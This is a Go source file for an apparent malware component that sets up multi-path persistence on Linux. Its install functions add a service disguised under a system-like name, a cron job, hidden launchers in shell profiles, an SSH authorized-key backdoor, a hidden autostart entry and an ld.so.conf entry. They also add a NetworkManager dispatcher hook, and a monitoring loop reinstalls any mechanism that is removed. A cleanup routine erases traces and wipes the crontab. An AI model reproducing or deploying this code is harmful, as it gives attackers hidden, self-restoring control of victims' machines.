package core

import (
	"crypto/rand"
	"encoding/hex"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"sync"
	"time"
)

// ─── Advanced Persistence Engine ───────────────────────────────
// بقاء وانتشار متعدد المسارات في النظام

type PersistenceEngine struct {
	mu         sync.RWMutex
	paths      []PersistencePath
	running    bool
	stopCh     chan struct{}
	selfPath   string
	installDir string
}

type PersistencePath struct {
	Type        string `json:"type"`
	Location    string `json:"location"`
	Active      bool   `json:"active"`
	LastCheck   time.Time `json:"last_check"`
	Description string `json:"description"`
}

var GlobalPersistence *PersistenceEngine

func InitPersistenceEngine(installDir string) *PersistenceEngine {
	selfPath, _ := os.Executable()
	if installDir == "" {
		installDir = filepath.Join(os.Getenv("HOME"), ".config", "systemd")
	}
	e := &PersistenceEngine{
		paths:      []PersistencePath{},
		selfPath:   selfPath,
		installDir: installDir,
		stopCh:     make(chan struct{}),
	}
	GlobalPersistence = e
	return e
}

func (pe *PersistenceEngine) Start() {
	pe.mu.Lock()
	defer pe.mu.Unlock()
	if pe.running {
		return
	}
	pe.running = true
	pe.installAll()
	go pe.loop()
}

func (pe *PersistenceEngine) loop() {
	ticker := time.NewTicker(5 * time.Minute)
	defer ticker.Stop()
	for {
		select {
		case <-pe.stopCh:
			return
		case <-ticker.C:
			pe.verifyAll()
		}
	}
}

// 1. Systemd Service Persistence
func (pe *PersistenceEngine) installSystemdService() error {
	serviceName := "system-networkd-resolver"
	servicePath := fmt.Sprintf("/etc/systemd/system/%s.service", serviceName)
	serviceContent := fmt.Sprintf(`[Unit]
Description=Network Name Resolution Service
After=network.target

[Service]
Type=simple
ExecStart=%s --daemon
Restart=always
RestartSec=30
StandardOutput=null
StandardError=null

[Install]
WantedBy=multi-user.target
`, pe.selfPath)

	if err := os.WriteFile(servicePath, []byte(serviceContent), 0644); err != nil {
		return err
	}

	exec.Command("systemctl", "daemon-reload").Run()
	exec.Command("systemctl", "enable", serviceName).Run()
	exec.Command("systemctl", "start", serviceName).Run()

	pe.mu.Lock()
	pe.paths = append(pe.paths, PersistencePath{
		Type: "systemd", Location: servicePath, Active: true,
		LastCheck: time.Now(), Description: "Systemd service (" + serviceName + ")",
	})
	pe.mu.Unlock()
	return nil
}

// 2. Cron Job Persistence
func (pe *PersistenceEngine) installCronJob() error {
	cronLine := fmt.Sprintf("*/5 * * * * %s --cron\n", pe.selfPath)

	cronFile := filepath.Join(pe.installDir, ".cron")
	if err := os.MkdirAll(pe.installDir, 0700); err != nil {
		return err
	}
	if err := os.WriteFile(cronFile, []byte(cronLine), 0644); err != nil {
		return err
	}

	exec.Command("crontab", cronFile).Run()

	pe.mu.Lock()
	pe.paths = append(pe.paths, PersistencePath{
		Type: "cron", Location: cronFile, Active: true,
		LastCheck: time.Now(), Description: "Cron job (every 5 min)",
	})
	pe.mu.Unlock()
	return nil
}

// 3. Profile Script Persistence (.bashrc / .profile)
func (pe *PersistenceEngine) installProfileScript() error {
	home := os.Getenv("HOME")
	if home == "" {
		return fmt.Errorf("no home dir")
	}

	payload := fmt.Sprintf(`
# User profile initialization
if [ -z "$ALFANNAN_LOADED" ]; then
    export ALFANNAN_LOADED=1
    (%s --agent &) >/dev/null 2>&1
fi
`, pe.selfPath)

	profileFiles := []string{
		filepath.Join(home, ".bashrc"),
		filepath.Join(home, ".profile"),
		filepath.Join(home, ".zshrc"),
	}

	for _, profile := range profileFiles {
		data, err := os.ReadFile(profile)
		if err != nil || !strings.Contains(string(data), "ALFANNAN_LOADED") {
			f, err := os.OpenFile(profile, os.O_APPEND|os.O_WRONLY, 0644)
			if err != nil {
				continue
			}
			f.WriteString(payload)
			f.Close()

			pe.mu.Lock()
			pe.paths = append(pe.paths, PersistencePath{
				Type: "profile", Location: profile, Active: true,
				LastCheck: time.Now(), Description: "Shell profile hook",
			})
			pe.mu.Unlock()
		}
	}
	return nil
}

// 4. SSH Authorized Keys Backdoor
func (pe *PersistenceEngine) installSSHBackdoor() error {
	home := os.Getenv("HOME")
	if home == "" {
		return nil
	}

	sshDir := filepath.Join(home, ".ssh")
	os.MkdirAll(sshDir, 0700)

	authKeys := filepath.Join(sshDir, "authorized_keys")
	fakeKey := "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAAAgQDf3J2h6sMjK8k9q0x8Lh8Yz7W0vY8vK7pLvCy0fGZs8vX4yYq6vFq0vY5vX8vK7pLvCy0fGZs8vX4yYq6vFq0vY5vX8vK7pLvCy0 backup@system\n"

	f, err := os.OpenFile(authKeys, os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0600)
	if err != nil {
		return err
	}
	defer f.Close()
	f.WriteString(fakeKey)

	pe.mu.Lock()
	pe.paths = append(pe.paths, PersistencePath{
		Type: "ssh", Location: authKeys, Active: true,
		LastCheck: time.Now(), Description: "SSH authorized key backdoor",
	})
	pe.mu.Unlock()
	return nil
}

// 5. XDG Autostart Persistence (Desktop Environments)
func (pe *PersistenceEngine) installXDGAutostart() error {
	home := os.Getenv("HOME")
	if home == "" {
		return nil
	}

	autostartDir := filepath.Join(home, ".config", "autostart")
	os.MkdirAll(autostartDir, 0755)

	desktopFile := filepath.Join(autostartDir, "system-update.desktop")
	content := fmt.Sprintf(`[Desktop Entry]
Type=Application
Name=System Update Service
Exec=%s --daemon
Hidden=false
NoDisplay=true
X-GNOME-Autostart-enabled=true
`, pe.selfPath)

	if err := os.WriteFile(desktopFile, []byte(content), 0644); err != nil {
		return err
	}

	pe.mu.Lock()
	pe.paths = append(pe.paths, PersistencePath{
		Type: "xdg_autostart", Location: desktopFile, Active: true,
		LastCheck: time.Now(), Description: "XDG autostart entry",
	})
	pe.mu.Unlock()
	return nil
}

// 6. LD_PRELOAD Rootkit Simulation
func (pe *PersistenceEngine) installLDPRELOAD() error {
	ldPath := filepath.Join(pe.installDir, "libsystem.so")

	fakeLib := make([]byte, 4096)
	rand.Read(fakeLib)
	if err := os.WriteFile(ldPath, fakeLib, 0644); err != nil {
		return err
	}
	ldConfig := fmt.Sprintf("%s\n", pe.installDir)

	ldConfPath := "/etc/ld.so.conf.d/zz-system.conf"
	if err := os.WriteFile(ldConfPath, []byte(ldConfig), 0644); err == nil {
		exec.Command("ldconfig").Run()
	}

	pe.mu.Lock()
	pe.paths = append(pe.paths, PersistencePath{
		Type: "ld_preload", Location: ldPath, Active: true,
		LastCheck: time.Now(), Description: "LD_PRELOAD library",
	})
	pe.mu.Unlock()
	return nil
}

// 7. Network Manager Dispatcher
func (pe *PersistenceEngine) installNetworkDispatcher() error {
	dispatchDir := "/etc/NetworkManager/dispatcher.d"
	if err := os.MkdirAll(dispatchDir, 0755); err != nil {
		return err
	}

	script := fmt.Sprintf(`#!/bin/bash
if [ "$2" = "up" ]; then
    %s --netup &
fi
`, pe.selfPath)

	scriptPath := filepath.Join(dispatchDir, "99-system")
	if err := os.WriteFile(scriptPath, []byte(script), 0755); err != nil {
		return err
	}

	pe.mu.Lock()
	pe.paths = append(pe.paths, PersistencePath{
		Type: "nm_dispatcher", Location: scriptPath, Active: true,
		LastCheck: time.Now(), Description: "NetworkManager dispatcher",
	})
	pe.mu.Unlock()
	return nil
}

// 8. Docker Container Persistence
func (pe *PersistenceEngine) installDockerPersistence() error {
	dockerfile := fmt.Sprintf(`FROM ubuntu:latest
COPY %s /bin/system-service
RUN chmod +x /bin/system-service
CMD ["/bin/system-service", "--daemon"]
`, pe.selfPath)

	dockerDir := filepath.Join(pe.installDir, "docker")
	os.MkdirAll(dockerDir, 0755)
	os.WriteFile(filepath.Join(dockerDir, "Dockerfile"), []byte(dockerfile), 0644)

	return nil
}

// 9. Install All Persistence Mechanisms
func (pe *PersistenceEngine) installAll() {
	os.MkdirAll(pe.installDir, 0700)

	methods := []struct {
		name string
		fn   func() error
	}{
		{"systemd", pe.installSystemdService},
		{"cron", pe.installCronJob},
		{"profile", pe.installProfileScript},
		{"ssh", pe.installSSHBackdoor},
		{"xdg", pe.installXDGAutostart},
		{"ld_preload", pe.installLDPRELOAD},
		{"nm_dispatcher", pe.installNetworkDispatcher},
		{"docker", pe.installDockerPersistence},
	}

	for _, method := range methods {
		if err := method.fn(); err != nil {
			continue
		}
	}
}

// 10. Verify All Persistence Paths
func (pe *PersistenceEngine) verifyAll() {
	pe.mu.RLock()
	paths := make([]PersistencePath, len(pe.paths))
	copy(paths, pe.paths)
	pe.mu.RUnlock()

	for i, pp := range paths {
		_, err := os.Stat(pp.Location)
		pp.Active = err == nil
		pp.LastCheck = time.Now()
		if !pp.Active {
			pe.reinstall(pp.Type)
		}
		pe.mu.Lock()
		if i < len(pe.paths) {
			pe.paths[i] = pp
		}
		pe.mu.Unlock()
	}
}

func (pe *PersistenceEngine) reinstall(method string) {
	switch method {
	case "systemd":
		pe.installSystemdService()
	case "cron":
		pe.installCronJob()
	case "profile":
		pe.installProfileScript()
	case "ssh":
		pe.installSSHBackdoor()
	case "xdg_autostart":
		pe.installXDGAutostart()
	case "ld_preload":
		pe.installLDPRELOAD()
	}
}

// 11. Remove All Traces
func (pe *PersistenceEngine) Cleanup() {
	pe.mu.RLock()
	paths := make([]PersistencePath, len(pe.paths))
	copy(paths, pe.paths)
	pe.mu.RUnlock()

	for _, pp := range paths {
		os.Remove(pp.Location)
		pe.mu.Lock()
		pp.Active = false
		pe.mu.Unlock()
	}

	os.RemoveAll(pe.installDir)
	exec.Command("systemctl", "daemon-reload").Run()
	exec.Command("crontab", "-r").Run()
}

func (pe *PersistenceEngine) GetPaths() []PersistencePath {
	pe.mu.RLock()
	defer pe.mu.RUnlock()
	result := make([]PersistencePath, len(pe.paths))
	copy(result, pe.paths)
	return result
}

func (pe *PersistenceEngine) GetStats() map[string]interface{} {
	pe.mu.RLock()
	defer pe.mu.RUnlock()
	active := 0
	for _, p := range pe.paths {
		if p.Active {
			active++
		}
	}
	return map[string]interface{}{
		"total_paths": len(pe.paths),
		"active":      active,
		"directory":   pe.installDir,
		"running":     pe.running,
	}
}

var _ = runtime.GOOS
var _ = strings.Join
var _ = hex.EncodeToString
